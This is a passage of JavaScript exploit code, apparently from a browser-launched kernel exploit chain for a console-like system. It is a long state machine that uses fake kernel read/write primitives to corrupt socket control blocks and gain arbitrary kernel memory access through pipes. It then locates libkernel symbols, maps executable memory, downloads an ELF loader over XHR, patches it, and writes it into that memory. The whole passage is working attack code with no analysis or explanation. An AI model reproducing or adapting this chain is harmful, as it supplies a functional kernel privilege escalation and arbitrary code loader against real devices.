          if (numAt(0) !== 0) { sb('KRECON_DQ115_FAIL', 'setv'); st = 72; break; }
          add64(q115FilesLo, q115FilesHi, 8 + 0x30 * q115MasterFd);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 173;
          break;
        case 173:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'mfile'); st = 72; break; }
          rq(stage + 0x2000); var q115MfpLo = R_LO, q115MfpHi = R_HI;
          if (q115MfpHi < 0xffff8000) { sb('KRECON_DQ115_FAIL', 'mfilep'); st = 72; break; }
          qFakeRead(q115MfpLo, q115MfpHi, 8, 0x2000);
          st = 174;
          break;
        case 174:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'mobj'); st = 72; break; }
          rq(stage + 0x2000); q115MasterObjLo = R_LO; q115MasterObjHi = R_HI;
          sb('KRECON_DQ115_MOBJ', 'obj=' + h32(q115MasterObjHi) + ':' + h32(q115MasterObjLo));
          if (q115MasterObjHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115MasterObjLo, q115MasterObjHi, 0x40, 0x2000);
          st = 175;
          break;
        case 175:
          if (numAt(3) !== 0x40) { sb('KRECON_DQ115_FAIL', 'mobjrd'); st = 72; break; }
          rq(stage + 0x2000); q115MasterCnt = R_LO;
          rq(stage + 0x2018); q115MasterPcbLo = R_LO; q115MasterPcbHi = R_HI;
          sb('KRECON_DQ115_MPCB', 'cnt=' + h32(q115MasterCnt) + '|pcb=' + h32(q115MasterPcbHi) + ':' + h32(q115MasterPcbLo));
          if (q115MasterPcbHi < 0xffff8000) { st = 72; break; }
          add64(q115MasterPcbLo, q115MasterPcbHi, 0x120);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 176;
          break;
        case 176:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'minp'); st = 72; break; }
          rq(stage + 0x2000); q115MasterInpLo = R_LO; q115MasterInpHi = R_HI;
          if (q115MasterInpHi < 0xffff8000) { st = 72; break; }
          add64(q115FilesLo, q115FilesHi, 8 + 0x30 * q115VictimFd);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 177;
          break;
        case 177:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'vfile'); st = 72; break; }
          rq(stage + 0x2000); var q115VfpLo = R_LO, q115VfpHi = R_HI;
          if (q115VfpHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115VfpLo, q115VfpHi, 8, 0x2000);
          st = 178;
          break;
        case 178:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'vobj'); st = 72; break; }
          rq(stage + 0x2000); q115VictimObjLo = R_LO; q115VictimObjHi = R_HI;
          if (q115VictimObjHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115VictimObjLo, q115VictimObjHi, 0x40, 0x2000);
          st = 179;
          break;
        case 179:
          if (numAt(3) !== 0x40) { sb('KRECON_DQ115_FAIL', 'vobjrd'); st = 72; break; }
          rq(stage + 0x2000); q115VictimCnt = R_LO;
          rq(stage + 0x2018); q115VictimPcbLo = R_LO; q115VictimPcbHi = R_HI;
          if (q115VictimPcbHi < 0xffff8000) { st = 72; break; }
          add64(q115VictimPcbLo, q115VictimPcbHi, 0x120);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 180;
          break;
        case 180:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'vinp'); st = 72; break; }
          rq(stage + 0x2000); q115VictimInpLo = R_LO; q115VictimInpHi = R_HI;
          if (q115VictimInpHi < 0xffff8000) { st = 72; break; }
          sb('KRECON_DQ115_KPTR', 'mobj=' + h32(q115MasterObjHi) + ':' + h32(q115MasterObjLo) + '|mcnt=' + h32(q115MasterCnt) + '|mpcb=' + h32(q115MasterPcbHi) + ':' + h32(q115MasterPcbLo) + '|minp=' + h32(q115MasterInpHi) + ':' + h32(q115MasterInpLo) + '|vobj=' + h32(q115VictimObjHi) + ':' + h32(q115VictimObjLo) + '|vcnt=' + h32(q115VictimCnt) + '|vinp=' + h32(q115VictimInpHi) + ':' + h32(q115VictimInpLo));
          add64(q115MasterInpLo, q115MasterInpHi, 0x10);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 181;
          break;
        case 181:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'oldinp'); st = 72; break; }
          rq(stage + 0x2000); q115OldInpLo = R_LO; q115OldInpHi = R_HI;
          add64(q115MasterInpLo, q115MasterInpHi, 0xc0);
          qFakeRead(ALO, AHI, 4, 0x2000);
          st = 182;
          break;
        case 182:
          if (numAt(3) !== 4) { sb('KRECON_DQ115_FAIL', 'oldtc'); st = 72; break; }
          rq(stage + 0x2000); q115OldTclass = R_LO;
          w32(stage + 0x3160, (q115MasterCnt + 1) >>> 0);
          qFakeWrite(q115MasterObjLo, q115MasterObjHi, 4, 0x3160);
          st = 183;
          break;
        case 183:
          if (numAt(3) !== 4) { sb('KRECON_DQ115_FAIL', 'wrmcnt'); st = 72; break; }
          w32(stage + 0x3164, (q115VictimCnt + 1) >>> 0);
          qFakeWrite(q115VictimObjLo, q115VictimObjHi, 4, 0x3164);
          st = 184;
          break;
        case 184:
          if (numAt(3) !== 4) { sb('KRECON_DQ115_FAIL', 'wrvcnt'); st = 72; break; }
          add64(q115VictimInpLo, q115VictimInpHi, 0x10);
          w32(stage + 0x3168, ALO); w32(stage + 0x316C, AHI);
          add64(q115MasterInpLo, q115MasterInpHi, 0x10);
          qFakeWrite(ALO, AHI, 8, 0x3168);
          st = 185;
          break;
        case 185:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'wrovr'); st = 72; break; }
          w32(stage + 0x3170, 0x13370000);
          add64(q115MasterInpLo, q115MasterInpHi, 0xc0);
          qFakeWrite(ALO, AHI, 4, 0x3170);
          st = 186;
          break;
        case 186:
          if (numAt(3) !== 4) { sb('KRECON_DQ115_FAIL', 'wrtclass'); st = 72; break; }
          add64(q115MasterInpLo, q115MasterInpHi, 0x10);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 187;
          break;
        case 187:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'ovrrd'); st = 72; break; }
          rq(stage + 0x2000);
          add64p(q115VictimInpLo, q115VictimInpHi, 0x10, 0);
          var q115Ov1 = (R_LO === BLO && R_HI === BHI) ? 1 : 0;
          sb('KRECON_DQ115_OVR10', 'ok=' + q115Ov1 + '|val=' + h32(R_HI) + ':' + h32(R_LO) + '|want=' + h32(BHI) + ':' + h32(BLO));
          if (!q115Ov1) { st = 72; break; }
          add64(q115MasterInpLo, q115MasterInpHi, 0xc0);
          qFakeRead(ALO, AHI, 4, 0x2000);
          st = 188;
          break;
        case 188:
          if (numAt(3) !== 4) { sb('KRECON_DQ115_FAIL', 'tcrd'); st = 72; break; }
          rq(stage + 0x2000);
          var q115Ov2 = (R_LO === 0x13370000) ? 1 : 0;
          sb('KRECON_DQ115_OVRTC', 'val=' + h32(R_LO) + '|ok=' + q115Ov2);
          if (!q115Ov2) { st = 72; break; }
          add64p(bufLo, bufHi, 0x1800, 0);
          q115SdkLo = BLO; q115SdkHi = BHI;
          sb('KRECON_DQ115_SDKT', 'target=' + h32(q115SdkHi) + ':' + h32(q115SdkLo));
          w32(stage + 0x1D600, q115SdkLo); w32(stage + 0x1D604, q115SdkHi);
          w32(stage + 0x1D608, 0); w32(stage + 0x1D60C, 0); w32(stage + 0x1D610, 0);
          w32(stage + 0x1D640, 0x55667788); w32(stage + 0x1D644, 0x11223344);
          w32(stage + 0x1D648, 0); w32(stage + 0x1D64C, 0); w32(stage + 0x1D650, 0);
          req(105, q115MasterFd, 41, 46, stage + 0x1D600, 20, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D640, 20, 0);
          st = 189;
          break;
        case 189:
          var q115Sr1 = numAt(0), q115Sr2 = numAt(1);
          sb('KRECON_DQ115_SDKWR', 'setm=' + h32(q115Sr1) + '|setv=' + h32(q115Sr2));
          if (q115Sr1 !== 0 || q115Sr2 !== 0) { st = 72; break; }
          qFakeRead(q115SdkLo, q115SdkHi, 8, 0x2000);
          st = 190;
          break;
        case 190:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'sdkrd'); st = 72; break; }
          rq(stage + 0x2000);
          var q115SwOk = (R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_SDKWRCHK', 'val=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115SwOk);
          if (!q115SwOk) { st = 72; break; }
          w32(stage + 0x1D600, q115KpipeLo); w32(stage + 0x1D604, q115KpipeHi);
          w32(stage + 0x1D608, 0); w32(stage + 0x1D60C, 0); w32(stage + 0x1D610, 0);
          w32(stage + 0x1D660, 0x40000000); w32(stage + 0x1D664, 0x40000000);
          w32(stage + 0x1D668, 0); w32(stage + 0x1D66C, 0); w32(stage + 0x1D670, 0);
          req(105, q115MasterFd, 41, 46, stage + 0x1D600, 20, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D660, 20, 0);
          st = 191;
          break;
        case 191:
          var q115Cr1 = numAt(0), q115Cr2 = numAt(1);
          if (q115Cr1 !== 0 || q115Cr2 !== 0) { sb('KRECON_DQ115_FAIL', 'cow1'); st = 72; break; }
          add64p(q115KpipeLo, q115KpipeHi, 12, 0);
          var q115K12Lo = BLO, q115K12Hi = BHI;
          w32(stage + 0x1D600, q115K12Lo); w32(stage + 0x1D604, q115K12Hi);
          w32(stage + 0x1D608, 0); w32(stage + 0x1D60C, 0); w32(stage + 0x1D610, 0);
          w32(stage + 0x1D680, 0x40000000);
          w32(stage + 0x1D684, q115SdkLo); w32(stage + 0x1D688, q115SdkHi);
          w32(stage + 0x1D68C, 0); w32(stage + 0x1D690, 0);
          req(105, q115MasterFd, 41, 46, stage + 0x1D600, 20, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D680, 20, 0);
          st = 192;
          break;
        case 192:
          var q115Co1 = numAt(0), q115Co2 = numAt(1);
          if (q115Co1 !== 0 || q115Co2 !== 0) { sb('KRECON_DQ115_FAIL', 'cow2'); st = 72; break; }
          w32(stage + 0x1D6A0, 0); w32(stage + 0x1D6A4, 0);
          req(3, q115Pipe0, stage + 0x1D6A0, 8, 0, 0, 0);
          st = 193;
          break;
        case 193:
          var q115CopyRv = numAt(0);
          rq(stage + 0x1D6A0);
          var q115CopyOk = (q115CopyRv === 8 && R_LO === 0x55667788 && R_HI === 0x11223344) ? 1 : 0;
          sb('KRECON_DQ115_SDKCOPYOUT', 'rv=' + q115CopyRv + '|val=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115CopyOk);
          if (!q115CopyOk) { st = 72; break; }
          w32(stage + 0x1D600, q115KpipeLo); w32(stage + 0x1D604, q115KpipeHi);
          w32(stage + 0x1D608, 0); w32(stage + 0x1D60C, 0); w32(stage + 0x1D610, 0);
          w32(stage + 0x1D6B0, 0); w32(stage + 0x1D6B4, 0); w32(stage + 0x1D6B8, 0);
          w32(stage + 0x1D6BC, 0x40000000); w32(stage + 0x1D6C0, 0);
          req(105, q115MasterFd, 41, 46, stage + 0x1D600, 20, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D6B0, 20, 0);
          st = 194;
          break;
        case 194:
          var q115Ci1 = numAt(0), q115Ci2 = numAt(1);
          if (q115Ci1 !== 0 || q115Ci2 !== 0) { sb('KRECON_DQ115_FAIL', 'ciw1'); st = 72; break; }
          add64p(bufLo, bufHi, 0x1810, 0);
          q115Sdk2Lo = BLO; q115Sdk2Hi = BHI;
          add64p(q115KpipeLo, q115KpipeHi, 12, 0);
          w32(stage + 0x1D600, BLO); w32(stage + 0x1D604, BHI);
          w32(stage + 0x1D608, 0); w32(stage + 0x1D60C, 0); w32(stage + 0x1D610, 0);
          w32(stage + 0x1D6D0, 0x40000000);
          w32(stage + 0x1D6D4, q115Sdk2Lo); w32(stage + 0x1D6D8, q115Sdk2Hi);
          w32(stage + 0x1D6DC, 0); w32(stage + 0x1D6E0, 0);
          req(105, q115MasterFd, 41, 46, stage + 0x1D600, 20, 0);
          req(105, q115VictimFd, 41, 46, stage + 0x1D6D0, 20, 0);
          st = 195;
          break;
        case 195:
          var q115Ci3 = numAt(0), q115Ci4 = numAt(1);
          if (q115Ci3 !== 0 || q115Ci4 !== 0) { sb('KRECON_DQ115_FAIL', 'ciw2'); st = 72; break; }
          w32(stage + 0x1D700, 0x44332211); w32(stage + 0x1D704, 0x88776655);
          req(4, q115Pipe1, stage + 0x1D700, 8, 0, 0, 0);
          st = 196;
          break;
        case 196:
          var q115CiwRv = numAt(0);
          sb('KRECON_DQ115_SDKCOPYIN', 'wrv=' + q115CiwRv);
          qFakeRead(q115Sdk2Lo, q115Sdk2Hi, 8, 0x2000);
          st = 197;
          break;
        case 197:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'cird'); st = 72; break; }
          rq(stage + 0x2000);
          var q115CiOk = (q115CiwRv === 8 && R_LO === 0x44332211 && R_HI === 0x88776655) ? 1 : 0;
          sb('KRECON_DQ115_SDKCOPYINCHK', 'val=' + h32(R_HI) + ':' + h32(R_LO) + '|ok=' + q115CiOk);
          if (!q115CiOk) { st = 72; break; }
          w32(stage + 0x1D720, 0); w32(stage + 0x1D724, 0);
          req(649, 2, 8, stage + 0x1D720, 0, 0, 0);
          st = 198;
          break;
        case 198:
          q115ObjRv = numAt(0);
          rq(stage + 0x1D720); var q115PpLo = R_LO, q115PpHi = R_HI;
          var q115Magic = 0, q115Ver = 0, q115Ver0 = 0;
          if (q115ObjRv === 0 && q115PpHi < 0x2000 && q115PpLo !== 0) {
            var q115Pp = q115PpHi * 4294967296 + q115PpLo;
            rq(q115Pp + 8); q115Magic = R_LO;
            rq(q115Pp + 0x10); q115Ver0 = R_LO; q115Ver = R_HI;
          }
          q115SdkVer = q115Ver >>> 0;
          var q115Sel = (q115SdkVer >>> 16) & 0xff;
          if (q115SdkVer === 0) q115Sel = 0x23;
          if (q115Sel < 0x15 || q115Sel > 0x40) q115Sel = 0x23;
          q115PatchByte = q115Sel;
          sb('KRECON_DQ115_OBJMEM', 'rv=' + pstr(0) + '|ptr=' + h32(q115PpHi) + ':' + h32(q115PpLo) + '|magic=' + h32(q115Magic) + '|ver0=' + h32(q115Ver0) + '|ver=' + h32(q115SdkVer) + '|sel=' + h32(q115PatchByte));
          add64(procLo, procHi, 0x3e8);
          qFakeRead(ALO, AHI, 8, 0x2000);
          st = 199;
          break;
        case 199:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'dynctx'); st = 72; break; }
          rq(stage + 0x2000); q115DynCtxLo = R_LO; q115DynCtxHi = R_HI;
          sb('KRECON_DQ115_DYNCTX', 'ctx=' + h32(q115DynCtxHi) + ':' + h32(q115DynCtxLo));
          if (q115DynCtxHi < 0xffff8000) { st = 72; break; }
          qFakeRead(q115DynCtxLo, q115DynCtxHi, 0x20, 0x2000);
          st = 200;
          break;
        case 200:
          if (numAt(3) !== 0x20) { sb('KRECON_DQ115_FAIL', 'dynctxrd'); st = 72; break; }
          rq(stage + 0x2000); q115ModLo = R_LO; q115ModHi = R_HI;
          q115ModCnt = 0;
          sb('KRECON_DQ115_MOD0', 'mod=' + h32(q115ModHi) + ':' + h32(q115ModLo));
          if (q115ModHi < 0xffff8000) { st = 72; break; }
          st = 201;
          break;
        case 201:
          qFakeRead(q115ModLo, q115ModHi, 0x180, 0x2000);
          st = 202;
          break;
        case 202:
          if (numAt(3) !== 0x180) { sb('KRECON_DQ115_FAIL', 'modrd'); st = 72; break; }
          rq(stage + 0x2000); q115NextLo = R_LO; q115NextHi = R_HI;
          rq(stage + 0x2008); q115PathLo = R_LO; q115PathHi = R_HI;
          rq(stage + 0x2028); q115ModHnd = R_LO;
          rq(stage + 0x2030); var q115MbLo = R_LO, q115MbHi = R_HI;
          if (q115PathHi < 0xffff8000) { sb('KRECON_DQ115_MODSKIP', 'n=' + q115ModCnt + '|path=' + h32(q115PathHi) + ':' + h32(q115PathLo)); q115ModLo = q115NextLo; q115ModHi = q115NextHi; q115ModCnt++; if (q115ModCnt >= 80 || q115ModHi < 0xffff8000) { st = 72; } else { st = 201; } break; }
          qFakeRead(q115PathLo, q115PathHi, 0x80, 0x2400);
          st = 203;
          break;
        case 203:
          var q115PStr = memChunkStr(stage + 0x2400, 0x80);
          var q115IsLk = q115PStr.indexOf('libkernel_web') >= 0 ? 1 : 0;
          sb('KRECON_DQ115_MODSCAN', 'n=' + q115ModCnt + '|h=' + q115ModHnd + '|base=' + h32(q115MbHi) + ':' + h32(q115MbLo) + '|path=' + q115PStr.slice(0, 56));
          if (q115IsLk) {
            q115LkBaseLo = q115MbLo; q115LkBaseHi = q115MbHi;
            add64(q115ModLo, q115ModHi, 0x148);
            qFakeRead(ALO, AHI, 8, 0x2000);
            st = 204;
          } else {
            q115ModLo = q115NextLo; q115ModHi = q115NextHi; q115ModCnt++;
            if (q115ModCnt >= 80 || q115ModHi < 0xffff8000) { sb('KRECON_DQ115_FAIL', 'nolibkernel'); st = 72; break; }
            st = 201;
          }
          break;
        case 204:
          if (numAt(3) !== 8) { sb('KRECON_DQ115_FAIL', 'dynsecrd'); st = 72; break; }
          rq(stage + 0x2000); q115LkDynLo = R_LO; q115LkDynHi = R_HI;
          sb('KRECON_DQ115_LK', 'base=' + h32(q115LkBaseHi) + ':' + h32(q115LkBaseLo) + '|h=' + q115ModHnd + '|dynsec=' + h32(q115LkDynHi) + ':' + h32(q115LkDynLo));
          if (q115LkDynHi < 0xffff8000 || q115LkBaseHi >= 0x4000 || (q115LkBaseHi === 0 && q115LkBaseLo < 0x10000)) { st = 72; break; }
          qFakeRead(q115LkDynLo, q115LkDynHi, 0x120, 0x2000);
          st = 205;
          break;
        case 205:
          if (numAt(3) !== 0x120) { sb('KRECON_DQ115_FAIL', 'dynsecd'); st = 72; break; }
          rq(stage + 0x2028); q115SymtabLo = R_LO; q115SymtabHi = R_HI;
          rq(stage + 0x2030); var q115SysLoSz = R_LO, q115SysHiSz = R_HI;
          rq(stage + 0x2038); q115StrtabLo = R_LO; q115StrtabHi = R_HI;
          rq(stage + 0x2040); var q115StrLoSz = R_LO, q115StrHiSz = R_HI;
          q115SymtabSz = q115SysLoSz; q115StrtabSz = q115StrLoSz;
          sb('KRECON_DQ115_DYNSEC', 'sym=' + h32(q115SymtabHi) + ':' + h32(q115SymtabLo) + '|symsz=' + q115SymtabSz + '|str=' + h32(q115StrtabHi) + ':' + h32(q115StrtabLo) + '|strsz=' + q115StrtabSz);
          if (q115SymtabHi < 0xffff8000 || q115StrtabHi < 0xffff8000 || q115SymtabSz <= 0 || q115SymtabSz > 0x80000 || q115StrtabSz <= 0 || q115StrtabSz > 0x40000) { sb('KRECON_DQ115_FAIL', 'dynsecsz'); st = 72; break; }
          q115ScanOff = 0; q115NidOff = -1;
          st = 206;
          break;
        case 206:
          q115ScanLen = q115StrtabSz - q115ScanOff;
          if (q115ScanLen > 0x1000) q115ScanLen = 0x1000;
          q115RdLen = q115ScanLen + 12;
          if (q115RdLen > q115StrtabSz - q115ScanOff) q115RdLen = q115StrtabSz - q115ScanOff;
          add64(q115StrtabLo, q115StrtabHi, q115ScanOff);
          qFakeRead(ALO, AHI, q115RdLen, 0x8000);
          st = 207;
          break;
        case 207:
          if (numAt(3) !== q115RdLen) { sb('KRECON_DQ115_FAIL', 'strrd'); st = 72; break; }
          var q115StrCh = memChunkStr(stage + 0x8000, q115RdLen);
          var q115Pos = q115StrCh.indexOf('HoLVWNanBBc');
          if (q115Pos >= 0) {
            q115NidOff = q115ScanOff + q115Pos;
            sb('KRECON_DQ115_NID', 'off=' + q115NidOff + '|strsz=' + q115StrtabSz);
            q115ScanOff = 0;
            st = 208;
          } else {
            q115ScanOff += q115ScanLen;
            if (q115ScanOff >= q115StrtabSz) { sb('KRECON_DQ115_FAIL', 'nidnf'); st = 72; break; }
            st = 206;
          }
          break;
        case 208:
          q115ScanLen = q115SymtabSz - q115ScanOff;
          if (q115ScanLen > 0xf00) q115ScanLen = 0xf00;
          q115ScanLen = q115ScanLen - (q115ScanLen % 24);
          if (q115ScanLen <= 0) { sb('KRECON_DQ115_FAIL', 'symend'); st = 72; break; }
          add64(q115SymtabLo, q115SymtabHi, q115ScanOff);
          qFakeRead(ALO, AHI, q115ScanLen, 0x8000);
          st = 209;
          break;
        case 209:
          if (numAt(3) !== q115ScanLen) { sb('KRECON_DQ115_FAIL', 'symrd'); st = 72; break; }
          var q115Found = 0, q115Jj, q115Stn, q115SvLo = 0, q115SvHi = 0;
          for (q115Jj = 0; q115Jj + 24 <= q115ScanLen; q115Jj += 24) {
            rq(stage + 0x8000 + q115Jj); q115Stn = R_LO;
            if (q115Stn === q115NidOff) {
              rq(stage + 0x8000 + q115Jj + 8); q115SvLo = R_LO; q115SvHi = R_HI;
              q115Found = 1;
              break;
            }
          }
          if (q115Found) {
            q115SymValLo = q115SvLo; q115SymValHi = q115SvHi;
            add64p(q115LkBaseLo, q115LkBaseHi, q115SymValLo, q115SymValHi);
            q115GetpidLo = BLO; q115GetpidHi = BHI;
            q115Getpid = q115GetpidHi * 4294967296 + q115GetpidLo;
            sb('KRECON_DQ115_GETPID', 'val=' + h32(q115SymValHi) + ':' + h32(q115SymValLo) + '|base=' + h32(q115LkBaseHi) + ':' + h32(q115LkBaseLo) + '|addr=' + h32(q115GetpidHi) + ':' + h32(q115GetpidLo));
            st = 210;
          } else {
            q115ScanOff += q115ScanLen;
            if (q115ScanOff >= q115SymtabSz) { sb('KRECON_DQ115_FAIL', 'symnf'); st = 72; break; }
            st = 208;
          }
          break;
        case 210:
          if (q115GetpidHi >= 0x4000 || q115Getpid < 0x10000) { sb('KRECON_DQ115_FAIL', 'gpaddr'); st = 72; break; }
          sb('KRECON_DQ115_GPADDR', 'addr=' + h32(q115GetpidHi) + ':' + h32(q115GetpidLo) + '|base=' + h32(q115LkBaseHi) + ':' + h32(q115LkBaseLo) + '|val=' + h32(q115SymValHi) + ':' + h32(q115SymValLo) + '|xom=nocheck');
          w32(bufVa, entLo[activeJ]);
          w32(bufVa + 4, entHi[activeJ]);
          setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
          req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
          req(240, tsVa, 0, 0, 0, 0, 0);
          q115Retry = 0;
          st = 230;
          break;
        case 230:
          req(92, hitFd, 3, 0, 0, 0, 0);
          st = 231;
          break;
        case 231:
          var q115FdFl = resB[0] >>> 0;
          var q115FdOk = (q115FdFl !== 3 && q115FdFl < 0x10000) ? 1 : 0;
          sb('KRECON_DQ115_FDREST', 'fcntl=' + pstr(0) + '|hitFd=' + hitFd + '|ok=' + q115FdOk + '|try=' + q115Retry);
          if (!q115FdOk) {
            q115Retry++;
            if (q115Retry > 4) { sb('KRECON_DQ115_FAIL', 'fdrestore'); st = 72; break; }
            w32(bufVa, entLo[activeJ]);
            w32(bufVa + 4, entHi[activeJ]);
            setCmd(bufVa, victimVa + chunkOff(entI[activeJ]) + entOff[activeJ], 8);
            req(54, gcFd, 0xC0108102, subVa, 0, 0, 0);
            req(240, tsVa, 0, 0, 0, 0, 0);
            st = 230;
            break;
          }
          st = 250;
          break;
        case 211:
          q115BigJx = numAt(0);
          sb('KRECON_DQ115_BIGJX', 'fd=' + pstr(0));
          if (q115BigJx <= 0 || q115BigJx > 0x100000) { sb('KRECON_DQ115_FAIL', 'bigjx'); st = 72; break; }
          req(477, 0, 0x80000, 7, 1, q115BigJx, 0);
          st = 212;
          break;
        case 212:
          var q115Map1 = numAt(0);
          sb('KRECON_DQ115_MAP1', 'rwx=' + h32(hi32(q115Map1)) + ':' + h32(lo32(q115Map1)));
          if (!(q115Map1 > 0x10000 && q115Map1 < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'rwxmap'); st = 72; break; }
          q115ElfBase = q115Map1;
          q115ElfDst = q115Map1;
          sb('KRECON_DQ115_ELFBASE', 'base=' + h32(hi32(q115ElfBase)) + ':' + h32(lo32(q115ElfBase)) + '|dst=' + h32(hi32(q115ElfDst)) + ':' + h32(lo32(q115ElfDst)) + '|mode=rwx7');
          st = 219;
          break;
        case 219:
          req(477, 0, 0x40000, 3, 0x1002, -1, 0);
          st = 220;
          break;
        case 220:
          q115StackBase = numAt(0);
          sb('KRECON_DQ115_STACK', 'base=' + h32(hi32(q115StackBase)) + ':' + h32(lo32(q115StackBase)));
          if (!(q115StackBase > 0x10000 && q115StackBase < 0x800000000000)) { sb('KRECON_DQ115_FAIL', 'stackmap'); st = 72; break; }
          q115StackTop = q115StackBase + 0x3F008;
          try {
            q115Xhr = new XMLHttpRequest();
            q115Xhr.open('GET', '/agent/elfldr.elf', false);
            try { q115Xhr.overrideMimeType('text/plain; charset=x-user-defined'); } catch (e115m) {}
            q115Xhr.send(null);
          } catch (e115x) { sb('KRECON_DQ115_FAIL', 'xhrex'); st = 72; break; }
          var q115St = q115Xhr.status;
          var q115Bin = q115Xhr.responseText || '';
          sb('KRECON_DQ115_FETCH', 'status=' + q115St + '|len=' + q115Bin.length);
          if (q115Bin.length < 0x10000) { sb('KRECON_DQ115_FAIL', 'fetchlen'); st = 72; break; }
          q115Raw = new Uint8Array(q115Bin.length);
          for (q115Xi = 0; q115Xi < q115Bin.length; q115Xi++) {
            var q115Ch = q115Bin.charCodeAt(q115Xi);
            q115Raw[q115Xi] = q115Ch >= 0xF780 ? (q115Ch - 0xF780 + 0x80) : (q115Ch & 0xff);
          }
          if (!(q115Raw[0] === 0x7f && q115Raw[1] === 0x45 && q115Raw[2] === 0x4c && q115Raw[3] === 0x46)) { sb('KRECON_DQ115_FAIL', 'elfmagic'); st = 72; break; }
          var q115PfN = 0, q115PfI = 0;
          for (q115PfI = 0; q115PfI + 8 <= q115Raw.length; q115PfI++) {
            if (q115Raw[q115PfI] === 0x81 && q115Raw[q115PfI + 1] === 0xfb && q115Raw[q115PfI + 2] === 0x00 && q115Raw[q115PfI + 3] === 0x00 && q115Raw[q115PfI + 4] === 0x22 && q115Raw[q115PfI + 5] === 0x14 && q115Raw[q115PfI + 6] === 0x0f && q115Raw[q115PfI + 7] === 0x84) {
              q115Raw[q115PfI + 4] = 0x23; q115PfN++;
            }
          }
          sb('KRECON_DQ115_ELFPAT', 'n=' + q115PfN + '|len=' + q115Raw.length);
          q115Phoff = q115U64(q115Raw, 0x20); q115Shoff = q115U64(q115Raw, 0x28); q115EntryOff = q115U64(q115Raw, 0x18);
          q115Phent = q115U16(q115Raw, 0x36); q115Phnum = q115U16(q115Raw, 0x38);
          q115Shent = q115U16(q115Raw, 0x3a); q115Shnum = q115U16(q115Raw, 0x3c);
          q115MinVa = 0xffffffff;
          for (q115I = 0; q115I < q115Phnum; q115I++) {
            q115P = q115Phoff + q115I * q115Phent;
            if (q115U32(q115Raw, q115P) !== 1) continue;
            q115Va = q115U64(q115Raw, q115P + 16); q115Mem = q115U64(q115Raw, q115P + 40);
            if (q115Mem !== 0 && q115Va < q115MinVa) q115MinVa = q115Va;
          }
          q115MinPage = q115MinVa - (q115MinVa % 4096);
          q115Bias = q115ElfBase - q115MinPage;
          q115Img = new Uint8Array(0x80000);
          for (q115I = 0; q115I < q115Phnum; q115I++) {
            q115P = q115Phoff + q115I * q115Phent;
            if (q115U32(q115Raw, q115P) !== 1) continue;
            q115Off = q115U64(q115Raw, q115P + 8);
            q115Va = q115U64(q115Raw, q115P + 16);
            q115Fsz = q115U64(q115Raw, q115P + 32);
            if (q115Fsz === 0) continue;
            q115Dst = q115Va - q115MinPage;
            for (q115J = 0; q115J < q115Fsz; q115J++) q115Img[q115Dst + q115J] = q115Raw[q115Off + q115J];
          }
          var q115RlCnt = 0, q115RlOff1 = 0, q115RlWant1Lo = 0, q115RlWant1Hi = 0;
          for (q115I = 0; q115I < q115Shnum; q115I++) {
            q115S = q115Shoff + q115I * q115Shent;
            if (q115U32(q115Raw, q115S + 4) !== 4) continue;
            q115Ro = q115U64(q115Raw, q115S + 24); q115Rsz = q115U64(q115Raw, q115S + 32);
            for (q115J = 0; q115J + 24 <= q115Rsz; q115J += 24) {
              q115Rp = q115Ro + q115J;
              q115Roff = q115U64(q115Raw, q115Rp);
              q115Rinfo = q115U32(q115Raw, q115Rp + 8);
              if (q115Rinfo !== 8) continue;
              q115Ralo = q115U32(q115Raw, q115Rp + 16); q115Rahi = q115U32(q115Raw, q115Rp + 20);
              q115Add = q115Rahi === 0 ? q115Ralo : (q115Rahi === 0xffffffff ? q115Ralo - 4294967296 : 0);
              q115Rval = q115Bias + q115Add;
              q115W64(q115Img, q115Roff - q115MinPage, (q115Rval % 4294967296) >>> 0, Math.floor(q115Rval / 4294967296) >>> 0);
              if (q115RlCnt === 0) { q115RlCnt = 1; q115RlOff1 = q115Roff - q115MinPage; q115RlWant1Lo = (q115Rval % 4294967296) >>> 0; q115RlWant1Hi = Math.floor(q115Rval / 4294967296) >>> 0; }
            }
          }
          q115ElfEntry = q115Bias + q115EntryOff;
          for (q115Xi = 0; q115Xi < 0x5e000; q115Xi += 8) {
            q115ILo = (q115Img[q115Xi] | (q115Img[q115Xi + 1] << 8) | (q115Img[q115Xi + 2] << 16) | (q115Img[q115Xi + 3] << 24)) >>> 0;
            q115IHi = (q115Img[q115Xi + 4] | (q115Img[q115Xi + 5] << 8) | (q115Img[q115Xi + 6] << 16) | (q115Img[q115Xi + 7] << 24)) >>> 0;
            wqh(q115ElfDst + q115Xi, q115ILo, q115IHi);
          }
          rq(q115ElfBase + 0x6B38); var q115PaLo = R_LO, q115PaHi = R_HI;
